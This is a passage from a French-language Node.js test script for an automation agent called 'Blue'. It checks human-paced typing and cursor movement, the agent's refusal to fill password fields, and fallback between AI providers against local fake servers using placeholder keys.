      chk(r3 && r3.fin === 'fait' && attentes >= 1 && JSON.stringify(f3.appels) === JSON.stringify(['fenetres', 'arbre:301', 'valeur:2:80', 'arbre:301', 'arbre:301'])
        && sortie3('p2') === P.PAUSEE_FOND && sortie3('p3').indexOf(P.PAUSEE_FOND) === 0 && /La fenêtre relue/.test(sortie3('p3')) && /La fenêtre relue/.test(sortie3('p1')) === false
        && r4 && r4.fin === 'fait' && f4.captures === 2 && Array.isArray(dernier4) && dernier4.some(b => b.type === 'tool_result' && b.tool_use_id === 'toolu_q1' && b.content === 'OK') && dernier4.some(b => b.type === 'text' && b.text === P.REVOIR) && dernier4.some(b => b.type === 'image' && b.source && b.source.data === '/9j/2'),
        'la pause (l\'idée 3) : un geste décidé avant elle n\'est pas joué après (ni la suite du tour), le modèle le sait (« relis la fenêtre ») et la tâche continue là où elle en était ; à l\'écran, rien ne part pendant la pause, puis une capture neuve part avec la demande suivante', { r3, attentes, appels: f3.appels, p1: sortie3('p1').slice(0, 100), p2: sortie3('p2'), r4, captures: f4.captures, dernier4: Array.isArray(dernier4) ? dernier4.map(b => b.type + ':' + (b.text || b.content || (b.source && b.source.data) || '')) : dernier4 });
      /* le vrai curseur glisse (l'idée 2) : un chemin en S, du point où il est à sa cible ; la fenêtre au premier plan, simulée */
      const ch = typeof E.chemin === 'function' ? E.chemin({ x: 0, y: 0 }, { x: 900, y: 300 }, 9) : [];
      const pas = ch.map((p, i) => i ? Math.hypot(p.x - ch[i - 1].x, p.y - ch[i - 1].y) : Math.hypot(p.x, p.y));
      const notes = [], e5 = new E.Ecran({ noter: c => notes.push(c), glisser: true }); e5.versEcran = c => ({ x: c[0], y: c[1] }); e5.curseur = { x: 10, y: 10 };
      try { await e5.bouger([610, 410]); } catch (e) { notes.push({ f: 'erreur', m: e.message }); }
      const e6 = new E.Ecran({ noter: () => {} }); e6.versEcran = c => ({ x: c[0], y: c[1] }); e6.curseur = { x: 10, y: 10 }; const notes6 = []; e6.noter = c => notes6.push(c);
      try { await e6.bouger([610, 410]); } catch (e) { }
      const dv = typeof E.Ecran.prototype.devant === 'function' ? await new E.Ecran({ premier: () => ({ app: { nom: 'frais' }, fenetre: 301, titre: 'Notes de frais' }) }).devant() : null;
      const dv0 = typeof E.Ecran.prototype.devant === 'function' ? await new E.Ecran({ premier: () => null }).devant() : 'absent';
      chk(ch.length === 9 && ch[8].x === 900 && ch[8].y === 300 && ch.every((p, i) => !i || (p.x >= ch[i - 1].x && p.y >= ch[i - 1].y)) && pas[0] < pas[4] && pas[8] < pas[4]
        && notes.length === 9 && notes.every(c => c.f === 'bouger') && notes[8].x === 610 && notes[8].y === 410 && notes[0].x > 10 && notes[0].x < 200 && notes6.length === 1
        && dv && dv.id === 301 && dv.titre === 'Notes de frais' && dv0 === null,
        'le vrai curseur glisse vers sa cible au lieu de sauter (l\'idée 2) : neuf pas en S, lents au départ et à l\'arrivée, le dernier sur la cible (en essai, un seul pas : rien ne bouge) ; la fenêtre au premier plan se lit (simulée), pour la pause en arrière-plan', { ch, pas: pas.map(Math.round), notes: notes.map(c => c.x + ',' + c.y), notes6, dv, dv0 });
    }
    claude.requetes.length = 0;
  }
  console.log('═══ LA FRAPPE D\'UNE PERSONNE : À L\'ÉCRAN, EN ARRIÈRE-PLAN, DANS LE NAVIGATEUR (dans Node seul, 03/12/2026)');
  {
    /* (03/12/2026 ; le propriétaire : « au lieu que les saisies apparaissent en one-shot, on peut avoir du streaming quand
       Blue remplit un formulaire pendant la navigation ? ») Partout où il remplit un champ, Blue tape comme une personne :
       environ 25 ms par caractère, par paquets au-delà, 1,5 s au plus par champ, la valeur finale exacte, et l'arrêt de la
       tâche coupe la frappe. À l'écran (ecran.cjs, les entrées notées), en arrière-plan (la valeur par préfixes croissants,
       un faux processus d'aide), et dans le navigateur (les deux fonctions de l'extension 0.4.1, copiées dans une page
       d'un Chromium sans tête : l'agent et les règles) ; un champ secret n'est jamais rempli. */
    let E = null; try { E = require(path.join(__dirname, '..', 'bureau', 'ecran.cjs')); } catch (e) { }
    if (!E) chk(false, 'bureau/ecran.cjs se charge dans Node', {});
    else {
      /* à l'écran : un texte court caractère par caractère (environ 25 ms chacun), un long par paquets en 1,5 s au plus,
         une tabulation reste la touche Tab ; l'arrêt coupe */
      const frappeEcran = async (texte, ms) => {
        const notes = [], e = new E.Ecran({ noter: c => notes.push(Object.assign({ ms: Date.now() }, c)), frappe: true }), ac = new AbortController();
        if (ms) setTimeout(() => ac.abort(), ms);
        const t0 = Date.now(); let coupe = false; try { await e.ecrire(texte, ac.signal); } catch (x) { coupe = !!(x && x.arret); }
        return { duree: Date.now() - t0, coupe: coupe, textes: notes.filter(c => c.f === 'texte').map(c => c.t), notes: notes };
      };
      const court = await frappeEcran('Bonjour Lomé'), long = await frappeEcran('Le taxi depuis l\'aéroport, puis le dîner avec le client. '.repeat(10).trim()), tab = await frappeEcran('Dupont\tAwa'), coupe = await frappeEcran('x'.repeat(400), 300);
      const longTexte = 'Le taxi depuis l\'aéroport, puis le dîner avec le client. '.repeat(10).trim();
      chk(court.textes.length === 12 && court.textes.join('') === 'Bonjour Lomé' && court.duree >= 200 && court.duree < 1500
        && long.textes.join('') === longTexte && long.textes.length >= 20 && long.textes.length < longTexte.length && long.duree <= 1700
        && tab.textes.join('') === 'DupontAwa' && tab.notes.some(c => c.f === 'vk' || /Tab/.test(JSON.stringify(c)))
        && coupe.coupe === true && coupe.textes.join('').length > 0 && coupe.textes.join('').length < 400,
        'à l\'écran, Blue tape comme une personne : un texte court caractère par caractère (environ 25 ms chacun), un long par paquets en 1,5 s au plus, le texte entier exact ; une tabulation reste la touche Tab ; l\'arrêt de la tâche coupe la frappe', { court: [court.textes.length, court.duree], long: [long.textes.length, long.duree], tab: tab.textes, coupe: [coupe.coupe, coupe.textes.join('').length] });
      /* en arrière-plan : la valeur par préfixes croissants, relue, puis entière ; un contrôle qui ne garde pas le préfixe tel
         quel (un format) la reçoit d'un coup ; l'arrêt coupe */
      const fond = async (texte, transforme, ms) => {
        const vus = [], ac = new AbortController(), e = new E.Ecran({ uia: c => { vus.push(c.texte); return { ok: true, fait: 'valeur', valeur: transforme ? transforme(c.texte) : c.texte }; } });
        if (ms) setTimeout(() => ac.abort(), ms);
        const t0 = Date.now(); let r = null, coupe = false;
        try { r = typeof e.frapperElement === 'function' ? await e.frapperElement(2, texte, ac.signal) : await e.agirElement('valeur', 2, texte, ac.signal); } catch (x) { coupe = !!(x && x.arret); }
        return { vus: vus, r: r, coupe: coupe, duree: Date.now() - t0 };
      };
      const f1 = await fond('124,50 euros'), f2 = await fond('Note du déplacement à Lomé, avec le taxi et le dîner. '.repeat(6).trim()), f3 = await fond('dupont awa', t => t.toUpperCase()), f4 = await fond('y'.repeat(300), null, 250);
      const croissants = l => l.every((x, i) => !i || (x.length > l[i - 1].length && x.startsWith(l[i - 1])));
      chk(f1.vus.length === 12 && croissants(f1.vus) && f1.vus[11] === '124,50 euros' && f1.r && f1.r.valeur === '124,50 euros' && f1.duree >= 200
        && f2.vus.length >= 20 && croissants(f2.vus) && f2.vus[f2.vus.length - 1].length > 300 && f2.duree <= 1700
        && f3.vus.length === 2 && f3.vus[0] === 'd' && f3.vus[1] === 'dupont awa' && f4.coupe === true && f4.vus.length > 0 && f4.vus.every(x => x.length < 300),
        'en arrière-plan, la valeur s\'écrit par préfixes croissants (ValuePattern), relue, au même rythme et dans la même borne de 1,5 s ; un contrôle qui ne garde pas un préfixe tel quel (un format) la reçoit d\'un coup ; l\'arrêt de la tâche coupe entre deux préfixes', { f1: f1.vus.length, f2: [f2.vus.length, f2.duree], f3: f3.vus, f4: [f4.coupe, f4.vus.length] });
    }
    /* dans le navigateur : les deux fonctions de l'extension 0.4.1, copiées dans une page d'essai d'un Chromium sans tête */
    const srcF = (() => { try { return fs.readFileSync(path.join(__dirname, '..', 'navigateur', 'fond.js'), 'utf8'); } catch (e) { return ''; } })();
    const fonctionDe = nom => { const i = srcF.indexOf('async function ' + nom + '('), j = i < 0 ? -1 : srcF.indexOf('\n}\n', i); return i < 0 || j < 0 ? '' : srcF.slice(i, j + 2); };
    const srcAgent = fonctionDe('pourAgent'), srcPage = fonctionDe('dansLaPage');
    let navF = null; try { navF = await pw.chromium.launch({ headless: true }).catch(() => pw.chromium.launch({ channel: 'chrome', headless: true })); } catch (e) { }
    if (!navF || !srcAgent || !srcPage) chk(false, 'un Chromium sans tête et les fonctions de l\'extension (navigateur/fond.js)', { nav: !!navF, agent: !!srcAgent, page: !!srcPage });
    else {
      try {
        const p = await navF.newPage(); p.setDefaultTimeout(15000);
        await p.setContent('<!doctype html><form><label for=t>Titre</label><input id=t><label for=d>Description</label><textarea id=d></textarea><label id=lr>Note</label><div id=r contenteditable="true" aria-labelledby=lr></div><label for=c>Code</label><input id=c type=password name=code></form>'
          + '<script>window.ev = []; for (const id of ["t", "d", "r", "c"]) for (const k of ["keydown", "input", "keyup", "change"]) document.getElementById(id).addEventListener(k, () => ev.push(id + ":" + k + ":" + (id === "r" ? document.getElementById(id).innerText : document.getElementById(id).value)));</script>');
        const appel = (src, quoi, a) => p.evaluate(([s, q, x]) => (0, eval)('(' + s + ')')(q, x), [src, quoi, a]);
        const evs = () => p.evaluate(() => window.ev.splice(0));
        const vu = await appel(srcAgent, 'voir', {}), ref = nom => +((new RegExp('\\[(\\d+)\\][^\\n]*« ' + nom + ' »').exec(vu.texte || '') || [])[1] || 0);
        let t0 = Date.now(); const a1 = await appel(srcAgent, 'agir', { ref: ref('Titre'), faire: 'remplir', valeur: 'Panne réseau' }); const d1 = Date.now() - t0, e1 = await evs();
        const in1 = e1.filter(x => /^t:input:/.test(x)).map(x => x.slice(8)), kd1 = e1.filter(x => /^t:keydown:/.test(x)).length, ch1 = e1.filter(x => /^t:change:/.test(x));
        const longD = 'Bonjour, le réseau du deuxième étage ne répond plus depuis ce matin ; merci de regarder. '.repeat(7).trim();
        t0 = Date.now(); const a2 = await appel(srcAgent, 'agir', { ref: ref('Description'), faire: 'remplir', valeur: longD }); const d2 = Date.now() - t0, e2 = await evs();
        const in2 = e2.filter(x => /^d:input:/.test(x));
        const a3 = await appel(srcAgent, 'agir', { ref: ref('Note'), faire: 'remplir', valeur: 'À voir avec Awa' }), e3 = await evs(), in3 = e3.filter(x => /^r:input:/.test(x));
        const a4 = await appel(srcAgent, 'agir', { ref: ref('Code'), faire: 'remplir', valeur: '1234' }), e4 = await evs();
        chk(a1 && a1.fait === true && a1.valeur === 'Panne réseau' && in1.length >= 12 && in1[in1.length - 1] === 'Panne réseau' && in1.every((x, i) => !i || x.length >= in1[i - 1].length) && kd1 >= 12 && ch1.length === 1 && e1.lastIndexOf(ch1[0]) > e1.lastIndexOf('t:input:Panne réseau') && d1 >= 200 && d1 < 1500
          && a2 && a2.fait === true && a2.valeur === longD.slice(0, 120) && in2.length >= 20 && in2.length < longD.length && d2 <= 1800 && (await p.evaluate(() => document.getElementById('d').value)) === longD
          && a3 && a3.fait === true && in3.length >= 2 && (await p.evaluate(() => document.getElementById('r').innerText)) === 'À voir avec Awa'
          && a4 && /champ secret/.test(a4.erreur || '') && !e4.length && (await p.evaluate(() => document.getElementById('c').value)) === '',
          'l\'agent du navigateur (extension 0.4.1) tape comme une personne : caractère par caractère par le setter natif, keydown, input et keyup à chaque pas, change une fois à la fin, environ 25 ms par caractère ; un long texte par paquets en 1,5 s au plus ; la valeur finale exacte et relue ; un champ riche par insertText, pas à pas ; un champ secret jamais rempli', { a1, d1, in1: in1.length, kd1, ch1: ch1.length, d2, in2: in2.length, a3, in3: in3.length, a4 });
        /* l'arrêt de la tâche : l'extension pose __blueArret ; la frappe s'arrête au pas suivant, la valeur reste un début */
        await p.evaluate(() => { document.getElementById('t').value = ''; window.ev = []; });
        const vu2 = await appel(srcAgent, 'voir', {}), ref2 = +((/\[(\d+)\][^\n]*« Titre »/.exec(vu2.texte || '') || [])[1] || 0);
        const enCours = appel(srcAgent, 'agir', { ref: ref2, faire: 'remplir', valeur: 'z'.repeat(300) });
        await new Promise(r => setTimeout(r, 250)); await p.evaluate(() => { globalThis.__blueArret = Date.now(); });
        const a5 = await enCours, v5 = await p.evaluate(() => document.getElementById('t').value);
        /* les règles (dansLaPage, « remplir ») : la même frappe, la même borne */
        await p.evaluate(() => { delete globalThis.__blueArret; document.getElementById('d').value = ''; window.ev = []; });
        const lu = await appel(srcPage, 'lire', {}), champD = (lu.champs || []).find(c => c.etiquette === 'Description');
        t0 = Date.now(); const a6 = champD ? await appel(srcPage, 'remplir', { champs: [{ i: champD.i, etiquette: champD.etiquette, valeur: 'Le poste 12 redémarre en boucle.' }] }) : null; const d6 = Date.now() - t0, e6 = await evs();
        chk(a5 && a5.coupe === true && v5.length > 0 && v5.length < 300 && /^z+$/.test(v5)
          && a6 && (a6.faits || []).length === 1 && e6.filter(x => /^d:input:/.test(x)).length >= 20 && (await p.evaluate(() => document.getElementById('d').value)) === 'Le poste 12 redémarre en boucle.' && d6 < 1500,
          'l\'arrêt de la tâche coupe la frappe du navigateur au pas suivant (la valeur reste un début) ; les règles de Blue (« remplir ») tapent de la même façon, la valeur finale exacte', { a5, v5: v5.length, a6, d6, e6: e6.filter(x => /^d:input:/.test(x)).length });
      } catch (e) { chk(false, 'la frappe dans le navigateur (une page d\'essai)', String(e && e.message || e).slice(0, 300)); }
      finally { await navF.close().catch(() => {}); }
    }
  }
  console.log('═══ LA RÉSERVE DES SERVICES D\'IA, ET LA RELÈVE DU PILOTAGE (dans Node seul)');
  {
    /* (03/12/2026, le propriétaire : « on a des clés Gemini et d'autres, fais juste l'intégration de tous ; pour le moment
       utilise toutes les ressources API, pas besoin de dissocier un truc pour Claude ou NVIDIA ou Google ») Le relais
       commun : des clés de plusieurs fournisseurs dans le même fichier (« NOM=valeur », ou une clé seule par sa forme ; une
       ligne qui n'est pas une IA ignorée) font une réserve, essayée dans son ordre ; chaque fournisseur reçoit sa clé à lui ;
       un quota (429) passe au modèle suivant puis au fournisseur suivant ; Gemini reçoit sa réflexion courte sans
       response_format ; un modèle choisi (« fournisseur:modèle ») est essayé seul. Le pilotage au format OpenAI : un
       crédit épuisé (402) passe au service suivant de la relève, et la tâche continue avec lui ; une demande refusée par
       son contenu (400) ne passe pas. Trois faux services ; rien ne sort du poste, aucune clé du poste n'est lue (la
       variable BLUE_IA_CLE tient lieu de fichier). */
    let R = null, P = null; try { R = require(path.join(__dirname, '..', 'relais.cjs')); P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    const fauxStatut = (code, corps) => { const requetes = []; const srv = http.createServer((rq, rs) => { let b = ''; rq.setEncoding('utf8'); rq.on('data', c => b += c); rq.on('end', () => {
      let j = {}; try { j = JSON.parse(b); } catch (e) { } const k = requetes.length; requetes.push({ cle: rq.headers.authorization || '', corps: j, brut: b });
      const c = typeof code === 'function' ? code(k, j) : code; rs.writeHead(c, { 'Content-Type': 'application/json' }); rs.end(JSON.stringify(c === 200 ? (typeof corps === 'function' ? corps(k, j) : corps) : { error: { message: 'refusé (' + c + ')' } })); }); });
      return new Promise(ok => srv.listen(0, '127.0.0.1', () => ok({ url: 'http://127.0.0.1:' + srv.address().port + '/v1/chat/completions', requetes: requetes, fermer: () => srv.close() }))); };
    if (!R || !R.FOURNISSEURS || !P) chk(false, 'la réserve des services d\'IA (relais.cjs : FOURNISSEURS, clesParFournisseur) et la relève du pilotage se chargent', { R: !!R, F: !!(R && R.FOURNISSEURS), P: !!P });
    else {
      const A = await fauxStatut(429), B = await fauxStatut(200, { choices: [{ message: { content: '{"reponse":"Bonjour de la relève."}' } }] }), G = await fauxStatut(200, { choices: [{ message: { content: '{"reponse":"Bonjour de Gemini."}' } }] });
      const avant = { cle: process.env.BLUE_IA_CLE, service: process.env.BLUE_IA_SERVICE, url: process.env.BLUE_IA_URL, modeles: process.env.BLUE_IA_MODELES }, urls = { groq: R.FOURNISSEURS.groq.url, deepseek: R.FOURNISSEURS.deepseek.url, google: R.FOURNISSEURS.google.url };
      let e1 = null, rep1 = null, rep2 = null;
      try {
        delete process.env.BLUE_IA_SERVICE; delete process.env.BLUE_IA_URL; delete process.env.BLUE_IA_MODELES;
        process.env.BLUE_IA_CLE = '# les clés de développement\nGROQ_API_KEY=gsk_essai_aaaaaaaaaaaaaaaa\nDEEPSEEK_API_KEY=sk-essai-bbbbbbbbbbbbbbbb\nAIzaEssaiCccccccccccccccccccc\nS3_BUCKET_SECRET=pas-une-cle-d-ia-du-tout-zzzz';
        R.FOURNISSEURS.groq.url = A.url; R.FOURNISSEURS.deepseek.url = B.url; R.FOURNISSEURS.google.url = G.url;
        e1 = R.regler({});
        const demander = o => new Promise(ok => R.relais(JSON.stringify(Object.assign({ json: true, messages: [{ role: 'system', content: 'Réponds en JSON.' }, { role: 'user', content: '<demande>bonjour</demande>' }] }, o || {})), (c, x) => ok(Object.assign({ code: c }, x)), () => {}));
        rep1 = await demander();
        rep2 = await demander({ modele: 'google:gemini-flash-latest' });
      } catch (x) { rep1 = rep1 || { erreur: String(x && x.message || x) }; }
      finally {
        Object.assign(R.FOURNISSEURS.groq, { url: urls.groq }); Object.assign(R.FOURNISSEURS.deepseek, { url: urls.deepseek }); Object.assign(R.FOURNISSEURS.google, { url: urls.google });
        for (const [k, v] of [['BLUE_IA_CLE', avant.cle], ['BLUE_IA_SERVICE', avant.service], ['BLUE_IA_URL', avant.url], ['BLUE_IA_MODELES', avant.modeles]]) { if (v === undefined) delete process.env[k]; else process.env[k] = v; }
        A.fermer(); B.fermer(); G.fermer();
      }
      const tout = [].concat(A.requetes, B.requetes, G.requetes).map(q => q.brut + q.cle).join('\n'), b0 = (B.requetes[0] || {}).corps || {}, g0 = (G.requetes[0] || {}).corps || {};
      chk(!!e1 && (e1.modeles || []).join() === 'groq:openai/gpt-oss-120b,groq:openai/gpt-oss-20b,deepseek:deepseek-flash,google:gemini-flash-lite-latest,google:gemini-flash-latest,google:gemini-3-flash-preview'
        && (e1.choix || [])[0] && e1.choix[0].nom === 'GPT-OSS 120B' && e1.choix[0].description === 'Groq' && e1.choix[3].description === 'Gemini' && e1.pret === true
        && rep1 && rep1.code === 200 && rep1.modele === 'deepseek:deepseek-flash' && /relève/.test(rep1.texte || '')
        && A.requetes.length === 2 && A.requetes.every(q => q.cle === 'Bearer gsk_essai_aaaaaaaaaaaaaaaa') && (A.requetes[0].corps || {}).model === 'openai/gpt-oss-120b' && (A.requetes[1].corps || {}).model === 'openai/gpt-oss-20b'
        && B.requetes.length === 1 && B.requetes[0].cle === 'Bearer sk-essai-bbbbbbbbbbbbbbbb' && b0.model === 'deepseek-flash' && b0.response_format && b0.response_format.type === 'json_object'
        && rep2 && rep2.code === 200 && rep2.modele === 'google:gemini-flash-latest' && G.requetes.length === 1 && G.requetes[0].cle === 'Bearer AIzaEssaiCccccccccccccccccccc' && g0.model === 'gemini-flash-latest' && g0.reasoning_effort === 'low' && !g0.response_format
        && !/pas-une-cle-d-ia/.test(tout),
        'la réserve : des clés de plusieurs fournisseurs font une liste, dans son ordre (Groq, DeepSeek, Gemini) ; chacun sa clé ; un quota passe au modèle puis au fournisseur suivant ; Gemini a sa réflexion courte ; un modèle choisi est essayé seul ; une ligne qui n\'est pas une IA ne part jamais',
        { modeles: e1 && e1.modeles, choix0: e1 && e1.choix && e1.choix[0], rep1, rep2, A: A.requetes.map(q => [q.cle.slice(0, 16), q.corps.model]), B: B.requetes.map(q => [q.cle.slice(0, 16), q.corps.model]), G: G.requetes.length });

      /* la relève du pilotage : le premier service n'a plus de crédit (402), le suivant fait la tâche ; puis un 400 ne passe pas */
      const fen = [{ id: 101, titre: 'Fiche client - Gestion', app: { nom: 'gestion', classe: 'WindowsForms10' } }];
      const arbreF = { id: 101, titre: 'Fiche client - Gestion', app: fen[0].app, elements: [{ n: 1, type: 'Text', nom: 'Nom' }, { n: 2, type: 'Edit', nom: 'Nom', p: 'v', v: '' }, { n: 3, type: 'CheckBox', nom: 'Recevoir les nouvelles', p: 't', c: 'non' }, { n: 4, type: 'Button', nom: 'Aide', p: 'i' }] };
      const ecranF = { capturer: async () => { throw new Error('aucune capture'); }, agir: async () => { throw new Error('aucune action à l\'écran'); }, destinataires: async () => [], fenetres: async () => fen, arbre: async () => arbreF, agirElement: async () => ({ ok: true, fait: 'invoque' }) };
      const C1 = await fauxStatut(402), C2 = await fauxOuvert(tour => tour === 0 ? [appelO('r1', 'lire_fenetre', { fenetre: 101 })] : [appelO('r2', 'terminer', { resume: 'La relève a lu la fiche.' })]);
      let p1 = null; try { p1 = await P.piloter({ tache: 'lis la fiche client', ecran: ecranF, arrierePlan: true, plateforme: 'win32', progres: () => {}, accord: async () => true,
        ouvert: { url: C1.url, cle: 'cle-premier', modele: 'modele-premier', nom: 'Gemini', delai: 5000, relais: [{ url: C2.url, cle: 'cle-releve', modele: 'modele-releve', nom: 'NVIDIA' }] } }); } catch (x) { p1 = { erreur: String(x && x.message || x) }; }
      const C3 = await fauxStatut(400), C4 = await fauxOuvert(() => [appelO('r3', 'terminer', { resume: 'Ne doit pas venir.' })]);
      let p2 = null; try { p2 = await P.piloter({ tache: 'lis la fiche client', ecran: ecranF, arrierePlan: true, plateforme: 'win32', progres: () => {}, accord: async () => true,
        ouvert: { url: C3.url, cle: 'cle-premier', modele: 'modele-premier', nom: 'Gemini', delai: 5000, relais: [{ url: C4.url, cle: 'cle-releve', modele: 'modele-releve', nom: 'NVIDIA' }] } }); } catch (x) { p2 = { erreur: String(x && x.message || x) }; }
      C1.fermer(); C2.fermer(); C3.fermer(); C4.fermer();
      chk(p1 && p1.fin === 'fait' && /La relève a lu la fiche/.test(p1.texte || '') && C1.requetes.length === 1 && C1.requetes[0].cle === 'Bearer cle-premier'
        && C2.requetes.length === 2 && C2.requetes.every(q => q.cle === 'Bearer cle-releve' && q.corps.model === 'modele-releve')
        && p2 && p2.fin === 'erreur' && C3.requetes.length === 1 && C4.requetes.length === 0,
        'la relève du pilotage : un service sans crédit (402) passe la main au suivant de la liste, avec sa clé et son modèle, et la tâche continue chez lui ; une demande refusée par son contenu (400) ne passe pas',
        { p1: p1 && { fin: p1.fin, texte: p1.texte, erreur: p1.erreur }, C1: C1.requetes.length, C2: C2.requetes.map(q => [q.cle, q.corps.model]), p2: p2 && { fin: p2.fin, texte: p2.texte }, C3: C3.requetes.length, C4: C4.requetes.length });
      /* la doublure (04/12/2026, « plus rapide et plus fluide ») : un service qui traîne, et la même demande part aussi avec
         la clé suivante du même service et du même modèle ; la première réponse est gardée, l'autre demande coupée. Un
         service qui répond à temps ne reçoit rien de plus, et jamais une doublure ne part vers un autre modèle ni un autre
         service. Par la boucle du pilotage elle-même ; le faux service répond selon la demande reçue, pas selon son rang. */
      const fauxLent = attente => { const requetes = []; const srv = http.createServer((rq, rs) => { let b = ''; rq.setEncoding('utf8'); rq.on('data', c => b += c); rq.on('end', () => {
        let j = {}; try { j = JSON.parse(b); } catch (e) { } const r = { cle: rq.headers.authorization || '', modele: j.model, coupee: false, repondue: false }; requetes.push(r);
        const suite = Array.isArray(j.messages) && j.messages.some(m => m && m.role === 'tool'), appels = suite ? [appelO('d2', 'terminer', { resume: 'La fiche est lue.' })] : [appelO('d1', 'lire_fenetre', { fenetre: 101 })];
        /* `attente` rend des millisecondes, ou { ms, code } pour un refus */
        const q = attente(requetes.length - 1, r), code = q && q.code || 200;
        const t = setTimeout(() => { r.repondue = true; rs.writeHead(code, { 'Content-Type': 'application/json' }); rs.end(JSON.stringify(code === 200 ? { choices: [{ message: { role: 'assistant', content: null, tool_calls: appels }, finish_reason: 'tool_calls' }], usage: { prompt_tokens: 1200, completion_tokens: 40 } } : { error: { message: 'refusé (' + code + ')' } })); }, q && q.ms !== undefined ? q.ms : q);
        rs.on('close', () => { if (!r.repondue) { r.coupee = true; clearTimeout(t); } }); }); });
        return new Promise(ok => srv.listen(0, '127.0.0.1', () => ok({ url: 'http://127.0.0.1:' + srv.address().port + '/v1/chat/completions', requetes: requetes, fermer: () => srv.close() }))); };
      const tacheD = async ouvert => { const t0 = Date.now(); let p = null; try { p = await P.piloter({ tache: 'lis la fiche client', ecran: ecranF, arrierePlan: true, plateforme: 'win32', progres: () => {}, accord: async () => true, ouvert: ouvert }); } catch (x) { p = { erreur: String(x && x.message || x) }; } return { fin: p && p.fin, erreur: p && p.erreur, ms: Date.now() - t0 }; };
      /* 1. la première demande traîne (3 s) : sa doublure part à 300 ms avec la deuxième clé, et répond */
      const D1 = await fauxLent(n => n === 0 ? 3000 : 30);
      const d1 = await tacheD({ url: D1.url, cle: 'cle-1', modele: 'modele-a', nom: 'Gemini', delai: 8000, doublure: 300, relais: [{ url: D1.url, cle: 'cle-2', modele: 'modele-a', nom: 'Gemini' }, { url: D1.url, cle: 'cle-3', modele: 'modele-b', nom: 'Gemini' }] });
      /* 2. le service répond à temps : aucune doublure */
      const D2 = await fauxLent(() => 30);
      const d2 = await tacheD({ url: D2.url, cle: 'cle-1', modele: 'modele-a', nom: 'Gemini', delai: 8000, doublure: 300, relais: [{ url: D2.url, cle: 'cle-2', modele: 'modele-a', nom: 'Gemini' }] });
      /* 3. il traîne (700 ms), mais la relève n'a que d'autres modèles et d'autres services : on l'attend, sans doublure */
      const D3 = await fauxLent(n => n === 0 ? 700 : 30), D4 = await fauxLent(() => 30);
      const d3 = await tacheD({ url: D3.url, cle: 'cle-1', modele: 'modele-a', nom: 'Gemini', delai: 8000, doublure: 300, relais: [{ url: D3.url, cle: 'cle-2', modele: 'modele-b', nom: 'Gemini' }, { url: D4.url, cle: 'cle-9', modele: 'modele-a', nom: 'NVIDIA' }] });
      await attendre(150);
      const clesD = S => S.requetes.map(q => q.cle.replace('Bearer ', '') + (q.coupee ? ' (coupée)' : '')).join(', ');
      D1.fermer(); D2.fermer(); D3.fermer(); D4.fermer();
      chk(d1.fin === 'fait' && d1.ms < 2500 && clesD(D1) === 'cle-1 (coupée), cle-2, cle-1' && D1.requetes.every(q => q.modele === 'modele-a')
        && d2.fin === 'fait' && clesD(D2) === 'cle-1, cle-1'
        && d3.fin === 'fait' && clesD(D3) === 'cle-1, cle-1' && D4.requetes.length === 0,
        'la doublure du pilotage : un service qui traîne, et la même demande part aussi avec la clé suivante du même modèle, dont la réponse est gardée (la première demande est coupée, et la tâche continue avec la première clé) ; un service qui répond à temps ne reçoit rien de plus ; jamais de doublure vers un autre modèle ni un autre service',
        { d1: d1, D1: clesD(D1), d2: d2, D2: clesD(D2), d3: d3, D3: clesD(D3), D4: D4.requetes.length });
      /* son réglage (« pilote »: { « doublure » } dans blue.json) : 0 s'en passe, et alors le service qui traîne est attendu */
      const D5 = await fauxLent(n => n === 0 ? 700 : 30);
      const d5 = await tacheD({ url: D5.url, cle: 'cle-1', modele: 'modele-a', nom: 'Gemini', delai: 8000, doublure: 0, relais: [{ url: D5.url, cle: 'cle-2', modele: 'modele-a', nom: 'Gemini' }] });
      D5.fermer();
      /* un quota atteint (429) pendant la tâche : la relève passe à la clé suivante, et plus aucune doublure ne part ensuite,
         même quand cette clé traîne et qu'une troisième attend (on ne double pas des demandes que le service compte) */
      const D6 = await fauxLent((n, q) => q.cle === 'Bearer cle-1' ? { ms: 30, code: 429 } : n === 2 ? 700 : 30);
      const d6 = await tacheD({ url: D6.url, cle: 'cle-1', modele: 'modele-a', nom: 'Gemini', delai: 8000, doublure: 300, relais: [{ url: D6.url, cle: 'cle-2', modele: 'modele-a', nom: 'Gemini' }, { url: D6.url, cle: 'cle-3', modele: 'modele-a', nom: 'Gemini' }] });
      await attendre(150); D6.fermer();
      const dd = typeof P.doublureDe === 'function' ? [undefined, null, 'vite', -5, 0, false, 4000, 20, 900000].map(v => P.doublureDe(v)) : null;
      chk(d5.fin === 'fait' && clesD(D5) === 'cle-1, cle-1' && d6.fin === 'fait' && clesD(D6) === 'cle-1, cle-2, cle-2' && !!dd && JSON.stringify(dd) === JSON.stringify([P.DOUBLURE, P.DOUBLURE, P.DOUBLURE, P.DOUBLURE, 0, 0, 4000, 100, 60000]) && P.DOUBLURE === 2500,
        'le réglage de la doublure : 0 (ou false) s\'en passe, et le service qui traîne est attendu avec la seule première clé ; un nombre de millisecondes la règle, borné de 100 à 60 000 ; toute autre valeur garde son délai de 2,5 s ; après un quota atteint (429) dans la tâche, plus aucune doublure ne part',
        { d5: d5, D5: clesD(D5), d6: d6, D6: clesD(D6), dd: dd, defaut: P.DOUBLURE });
    }
  }

  console.log('═══ CLAUDE SUR AMAZON BEDROCK : LE RELAIS ET LE PILOTAGE (dans Node seul)');
  {
    /* le relais commun (relais.cjs) et la boucle du pilotage (bureau/pilote.cjs), par le SDK pour Bedrock (celui du
       bureau), contre le faux service pris pour « bedrock-mantle » : la même API Messages, sous /anthropic. Le poste
       d'essai n'a ni dossier ~/.aws ni clés AWS le temps de cette partie : seul le jeton de Bedrock identifie. */
    let R = null, P = null, sdk = null;
    const duBureau = n => require(require.resolve(n, { paths: [path.join(__dirname, '..', 'bureau')] }));
    try { R = require(path.join(__dirname, '..', 'relais.cjs')); P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); sdk = { AnthropicBedrockMantle: duBureau('@anthropic-ai/bedrock-sdk').AnthropicBedrockMantle, Anthropic: duBureau('@anthropic-ai/sdk') }; } catch (e) { }
    if (!R || !P || !sdk || typeof R.modeleBedrock !== 'function') chk(false, 'le relais, le pilotage et le SDK pour Amazon Bedrock se chargent', { relais: !!R, pilote: !!P, sdk: !!sdk, bedrock: !!(R && R.modeleBedrock) });
    else {
      const adresse = 'http://127.0.0.1:' + fauxClaude.address().port + '/anthropic', maison = fs.mkdtempSync(path.join(os.tmpdir(), 'blue-aws-'));
